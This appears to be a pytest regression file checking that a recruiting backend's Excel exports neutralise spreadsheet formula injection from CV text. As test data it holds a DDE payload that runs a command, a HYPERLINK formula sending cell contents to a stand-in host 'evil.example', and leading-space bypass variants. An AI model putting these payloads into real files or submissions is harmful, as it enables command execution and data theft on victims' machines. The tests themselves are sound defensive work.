"""Untrusted CV text must never become a live formula in an export.

openpyxl stores a string beginning with "=" as a formula, so a candidate who
writes "=cmd|' /c calc'!A1" in their skills section had it evaluated by Excel
when the recruiter opened the workbook. The candidate workbook guarded its
table rows but not the Dashboard's skill list; the comparison workbook guarded
nothing at all.
"""
from __future__ import annotations

import json
from pathlib import Path

import pytest
from openpyxl import load_workbook

from backend.core.security import neutralise_formula
from backend.models.entities import Candidate
from backend.services.excel.compare_export import build_compare_workbook
from backend.services.excel.export_service import export_candidates
from backend.services.extraction.pipeline import process_cv_file
from backend.services.matching.candidate_service import compare_candidates
from tests.conftest import minimal_extraction

# A DDE payload, a link that would carry cell contents to another host, and the
# three other characters Excel reads as the start of a formula.
DDE = "=cmd|' /c calc'!A1"
HYPERLINK = '=HYPERLINK("http://evil.example/?"&A1,"Click")'
PLUS = "+1+1"
AT = "@SUM(1+1)"
MINUS = "-2-2"

CV_TEMPLATE = """{name}
{email} | +47 400 00 000 | {location}

PROFESSIONAL SUMMARY
An engineer with several years of experience building and running backend
services for employers across the Nordic region and further afield.

EXPERIENCE
{title}, {company}
January 2020 - Present
- Built and ran the backend services behind the ordering system.
- Looked after the deployment pipeline and the on-call rota.

EDUCATION
BSc Computer Science, {institution}, 2016 - 2020

SKILLS
{skills}
"""


def _hostile_payload(name: str, skill: str) -> dict:
    payload = minimal_extraction()
    payload["candidate"].update(name=name, email="eve@example.com", location=PLUS)
    payload["professional"].update(current_job_title=AT, current_company=PLUS,
                                   professional_summary=MINUS)
    payload["experience"] = [{
        "company": PLUS, "job_title": AT, "location": None,
        "start_date": "January 2020", "end_date": None, "is_current": True,
        "industry": None, "responsibilities": ["=1+1"], "achievements": [], "evidence": None,
    }]
    payload["education"] = [{
        "degree": "BSc Computer Science", "specialization": None, "institution": AT,
        "location": None, "start_year": 2016, "graduation_year": 2020,
        "grade": None, "evidence": None,
    }]
    payload["skills"] = {"technical": [skill, "Python"]}
    payload["certifications"] = []
    payload["strengths"] = [MINUS]
    payload["achievements"] = [PLUS]
    return payload


@pytest.fixture
def hostile(db, fake_provider, monkeypatch, tmp_path):
    """Two candidates whose every field starts with a formula character."""
    monkeypatch.setattr(
        "backend.services.extraction.pipeline.generate_summary_from_extraction",
        lambda extraction, text=None: None,
    )
    people = [(HYPERLINK, DDE, "eve.txt"), (PLUS, AT, "mallory.txt")]
    for name, skill, filename in people:
        path = tmp_path / filename
        path.write_text(
            CV_TEMPLATE.format(name=name, email="eve@example.com", location=PLUS,
                               title=AT, company=PLUS, institution=AT,
                               skills=f"{skill}, Python"),
            encoding="utf-8",
        )
        fake_provider.install(json.dumps(_hostile_payload(name, skill)))
        outcome = process_cv_file(db, path)
        assert outcome.status == "success", outcome.message
    db.commit()
    return db


def _candidate_ids(session) -> list[int]:
    return [candidate.id for candidate in session.query(Candidate).all()]


def formula_cells(path: Path) -> list[str]:
    """Every cell the workbook stores as a formula rather than as text."""
    workbook = load_workbook(path)
    return [
        f"{sheet.title}!{cell.coordinate}={cell.value!r}"
        for sheet in workbook.worksheets
        for row in sheet.iter_rows()
        for cell in row
        if cell.data_type == "f"
    ]


class TestTheCandidateWorkbook:
    def test_no_sheet_holds_a_formula(self, hostile):
        result = export_candidates(hostile, scope="all")
        hostile.commit()
        assert formula_cells(Path(result["path"])) == []

    def test_the_dashboard_skill_list_is_text(self, hostile):
        """The one write on that sheet that went in raw."""
        result = export_candidates(hostile, scope="all")
        hostile.commit()
        sheet = load_workbook(Path(result["path"]))["Dashboard"]
        skills = [
            cell.value for row in sheet.iter_rows() for cell in row
            if isinstance(cell.value, str) and "cmd" in cell.value
        ]
        assert skills, "the payload skill is not on the Dashboard at all"
        for value in skills:
            assert value.startswith("'"), value

    def test_an_ordinary_skill_is_not_disfigured(self, hostile):
        result = export_candidates(hostile, scope="all")
        hostile.commit()
        workbook = load_workbook(Path(result["path"]))
        values = {
            cell.value for sheet in workbook.worksheets
            for row in sheet.iter_rows() for cell in row
            if isinstance(cell.value, str)
        }
        assert "Python" in values
        assert "'Python" not in values


class TestTheComparisonWorkbook:
    def test_no_sheet_holds_a_formula(self, hostile):
        data = compare_candidates(hostile, _candidate_ids(hostile))
        assert formula_cells(build_compare_workbook(data)) == []

    def test_every_candidate_derived_value_is_text(self, hostile):
        data = compare_candidates(hostile, _candidate_ids(hostile))
        workbook = load_workbook(build_compare_workbook(data))
        suspects = [
            cell.value for sheet in workbook.worksheets
            for row in sheet.iter_rows() for cell in row
            if isinstance(cell.value, str) and cell.value[:1] in "=+-@"
        ]
        assert suspects == [], suspects


class TestTheGuardItself:
    @pytest.mark.parametrize("value", ["=1+1", DDE, HYPERLINK, PLUS, AT, MINUS, "\tx", "\rx"])
    def test_a_formula_character_is_defanged(self, value):
        assert neutralise_formula(value) == f"'{value}"

    @pytest.mark.parametrize(
        "value", [" =1+1", "  =cmd|' /c calc'!A1", " =1+1", " +1", "  @SUM(A1)", " -2+3"]
    )
    def test_a_leading_space_does_not_get_it_past_the_guard(self, value):
        """Excel ignores leading whitespace when deciding if a cell is a formula.

        The guard tested the first character, so " =cmd|' /c calc'!A1" went into
        the workbook live while the same text without the space was caught.
        """
        assert neutralise_formula(value) == f"'{value}"

    @pytest.mark.parametrize("value", ["Python", "C++", "", "Senior Engineer", ".NET", "3M"])
    def test_ordinary_text_is_untouched(self, value):
        assert neutralise_formula(value) == value

    @pytest.mark.parametrize("value", [" Python", "  Senior Engineer", " C++"])
    def test_ordinary_text_with_a_leading_space_is_still_untouched(self, value):
        assert neutralise_formula(value) == value

    @pytest.mark.parametrize("value", [None, 0, 7, -7, 7.5, True])
    def test_a_non_string_is_untouched(self, value):
        """A negative number must stay a number, not become the text "'-7"."""
        assert neutralise_formula(value) is value
